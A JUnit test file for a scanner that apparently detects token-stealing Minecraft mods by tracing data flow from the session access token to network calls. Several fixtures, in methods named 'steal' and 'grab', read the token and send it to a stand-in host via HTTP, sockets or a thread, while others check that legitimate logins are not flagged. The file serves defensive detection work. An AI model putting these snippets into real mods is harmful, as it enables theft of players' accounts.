package de.antirat;

import org.junit.jupiter.api.Test;

import javax.tools.ToolProvider;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.stream.Stream;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class FlowAnalyzerTest {

    /** Minimal stand-ins for Minecraft's User and authlib's session service. */
    private static final String SUPPORT = """
            class U { String getAccessToken() { return "t"; } }
            class S { void joinServer(java.util.UUID id, String token, String serverId) {} }
            """;

    /** Compiles all classes of one source file and runs them through the scanner as one mod. */
    private static ScanEngine.Result scanSource(String body) throws Exception {
        Path dir = Files.createTempDirectory("flow");
        Path src = dir.resolve("M.java");
        Files.writeString(src, "package m;\n" + SUPPORT + body, StandardCharsets.UTF_8);
        int rc = ToolProvider.getSystemJavaCompiler().run(null, null, null, "-d", dir.toString(), src.toString());
        if (rc != 0) throw new IllegalStateException("compile failed");
        ScanEngine e = new ScanEngine();
        try (Stream<Path> files = Files.walk(dir.resolve("m"))) {
            for (Path p : files.filter(f -> f.toString().endsWith(".class")).toList()) {
                e.acceptClass(Files.readAllBytes(p), "m/" + p.getFileName());
            }
        }
        return e.finish();
    }

    private static boolean flow(ScanEngine.Result r) {
        return r.findings.stream().anyMatch(f -> f.startsWith("DATA FLOW"));
    }

    @Test
    void directTokenToHttp() throws Exception {
        ScanEngine.Result r = scanSource("""
                public class M {
                  void steal(U u) throws Exception {
                    String t = u.getAccessToken();
                    var c = (java.net.HttpURLConnection) new java.net.URI("https://x.example/" + t).toURL().openConnection();
                    c.setDoOutput(true); c.getOutputStream().write(t.getBytes());
                  }
                }""");
        assertTrue(flow(r), r.findings.toString());
        assertTrue(r.score >= 10, "score " + r.score);
    }

    @Test
    void tokenStoredInFieldAndSentElsewhere() throws Exception {
        ScanEngine.Result r = scanSource("""
                public class M {
                  static String stash;
                  void grab(U u) { stash = u.getAccessToken(); }
                  void later() throws Exception { new java.net.Socket("x.example", 443).getOutputStream().write(stash.getBytes()); }
                }""");
        assertTrue(flow(r), r.findings.toString());
    }

    @Test
    void tokenSentFromLambdaThread() throws Exception {
        ScanEngine.Result r = scanSource("""
                public class M {
                  void steal(U u) {
                    String t = u.getAccessToken();
                    new Thread(() -> send(t)).start();
                  }
                  static void send(String t) {
                    try { java.net.http.HttpClient.newHttpClient().send(java.net.http.HttpRequest.newBuilder(
                        java.net.URI.create("https://x.example")).POST(java.net.http.HttpRequest.BodyPublishers.ofString(t)).build(),
                        java.net.http.HttpResponse.BodyHandlers.discarding()); } catch (Exception e) {}
                  }
                }""");
        assertTrue(flow(r), r.findings.toString());
    }

    @Test
    void mojangLoginIsNotAFlow() throws Exception {
        // typical SkyBlock mod: token -> joinServer (Mojang), then call own API with the server id
        ScanEngine.Result r = scanSource("""
                public class M {
                  void login(U u, S s) throws Exception {
                    String serverId = "abc";
                    s.joinServer(java.util.UUID.randomUUID(), u.getAccessToken(), serverId);
                    var c = (java.net.HttpURLConnection) new java.net.URI("https://api.example/auth?id=" + serverId).toURL().openConnection();
                    c.getResponseCode();
                  }
                }""");
        assertFalse(flow(r), r.findings.toString());
    }

    @Test
    void unrelatedTokenReadAndNetworkAreNotAFlow() throws Exception {
        ScanEngine.Result r = scanSource("""
                public class M {
                  boolean loggedIn(U u) { return !u.getAccessToken().isEmpty(); }
                  void fetchPrices() throws Exception {
                    new java.net.URI("https://api.example/prices").toURL().openStream().close();
                  }
                }""");
        assertFalse(flow(r), r.findings.toString());
    }

    @Test
    void fieldsWithAttributesDoNotBreakParsing() throws Exception {
        // constant + deprecated + generic fields carry attributes (like almost every Kotlin class)
        ScanEngine.Result r = scanSource("""
                public class M {
                  static final String NAME = "x"; @Deprecated static java.util.List<String> list; final long big = 5L;
                  void steal(U u) throws Exception {
                    new java.net.Socket("x.example", 443).getOutputStream().write(u.getAccessToken().getBytes());
                  }
                }""");
        assertTrue(flow(r), r.findings.toString());
    }

    @Test
    void parserSurvivesSwitchesAndWideInstructions() throws Exception {
        // tableswitch / lookupswitch / many locals must not break instruction decoding
        StringBuilder locals = new StringBuilder();
        for (int i = 0; i < 300; i++) locals.append("int v").append(i).append(" = ").append(i).append("; ");
        ScanEngine.Result r = scanSource("public class M { int f(int x, String s, U u) throws Exception { " + locals
                + " int y = switch (x) { case 1 -> 5; case 2 -> 7; case 3 -> 9; default -> 0; };"
                + " switch (s) { case \"aaa\" -> y++; case \"zzz\" -> y--; default -> {} }"
                + " v299 += y; String t = u.getAccessToken();"
                + " new java.net.Socket(\"x\", 1).getOutputStream().write(t.getBytes()); return v299; } }");
        assertTrue(flow(r), r.findings.toString());
    }
}
